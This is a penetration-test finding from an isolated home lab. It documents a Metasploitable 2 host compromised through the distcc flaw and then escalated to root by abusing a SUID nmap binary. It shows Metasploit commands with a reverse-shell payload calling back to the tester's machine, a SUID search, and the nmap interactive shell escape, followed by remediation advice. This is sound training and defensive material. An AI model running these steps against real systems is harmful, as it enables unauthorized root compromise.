# Pentest Finding — Local Privilege Escalation via SUID nmap

**Engagement:** Home lab / Metasploitable 2
**Date:** 24 December 2026
**Tester:** Harshit Gupta
**Target:** `192.168.56.101` (Metasploitable 2) — isolated host-only lab network

---

## Summary

Starting from a **low-privilege foothold** (the `daemon` user, obtained via the distcc exploit), the host was escalated to **root** by abusing a misconfigured SUID binary. `/usr/bin/nmap` was set SUID root, and this old nmap version supports an `--interactive` mode with a shell-escape (`!sh`). Because the binary runs with the owner's privileges (root), the escaped shell inherits root. This demonstrates the realistic attack chain **foothold → enumeration → privilege escalation**.

| | |
|---|---|
| **Severity** | 🟠 High (local privilege escalation to root) |
| **Vulnerability class** | Security misconfiguration — dangerous SUID binary (CWE-250 / GTFOBins) |
| **Starting privilege** | `daemon` (uid=1) |
| **Final privilege** | `root` (uid=0) |
| **Host** | Metasploitable 2 — Ubuntu 8.04, kernel 2.6.24-16 |

---

## 1. Initial foothold

A low-privilege shell was obtained via the distcc command-execution flaw (CVE-2004-2687):

```
msf > use exploit/unix/misc/distcc_exec
msf > set RHOSTS 192.168.56.101
msf > set LHOST 192.168.56.102
msf > set payload cmd/unix/reverse_perl
msf > exploit

[*] Command shell session 1 opened

whoami  -> daemon
```

> **Note:** the default bash reverse payload failed because the target's bash lacks `/dev/tcp` support. Switching to `cmd/unix/reverse_perl` (Perl is present on the target) produced a working shell — a reminder that payloads must match the target environment.

> *Evidence: `01-foothold-daemon.png`*

## 2. Enumeration

System and privilege enumeration from the `daemon` shell:

```
uname -a
Linux metasploitable 2.6.24-16-server #1 SMP ... i686 GNU/Linux

cat /etc/lsb-release
DISTRIB_DESCRIPTION="Ubuntu 8.04"

# Hunt for SUID binaries (run as owner, regardless of caller):
find / -perm -4000 -type f 2>/dev/null
...
/usr/bin/nmap        <-- abnormal: nmap should NOT be SUID
...
```

Most SUID results (`su`, `sudo`, `passwd`, `mount`) are normal. **`/usr/bin/nmap` being SUID root is a misconfiguration** and was selected as the escalation path.

> *Evidence: `02-enumeration-suid.png`*

## 3. Escalation

Old nmap versions include an interactive mode with a shell escape. Running the SUID-root binary and escaping yields a root shell:

```
# Upgrade to a proper TTY so the interactive program works:
python -c 'import pty; pty.spawn("/bin/bash")'

nmap --interactive
nmap> !sh

whoami  -> root
id      -> uid=0(root) gid=0(root)
```

Privilege successfully escalated from `daemon` to `root`.

> *Evidence: `03-root.png`*

---

## Impact

Any local low-privilege user (or any attacker who gains a foothold, e.g. via a web-app flaw landing as `www-data`) can escalate to full root. This turns a limited compromise into total system control: reading/altering any data, dumping credentials, installing persistence, and pivoting.

## Remediation

1. **Remove the SUID bit from nmap:** `chmod u-s /usr/bin/nmap`. nmap does not need SUID to function.
2. **Audit all SUID/SGID binaries** regularly (`find / -perm -4000 -type f`) and remove the bit from anything that doesn't strictly require it. Compare against a known-good baseline.
3. **Apply least privilege:** grant elevated rights only where essential, and prefer capabilities or `sudo` with tightly scoped rules over SUID binaries.
4. **Patch the host:** the kernel (2.6.24) and OS (Ubuntu 8.04) are end-of-life and carry many additional local-root vulnerabilities; upgrade to a supported release.
5. **Monitor** for interactive use of unusual SUID binaries and for shell spawns from them.

## References

- GTFOBins — nmap (SUID abuse)
- CWE-250: Execution with Unnecessary Privileges
- CVE-2004-2687 (distcc, initial foothold)
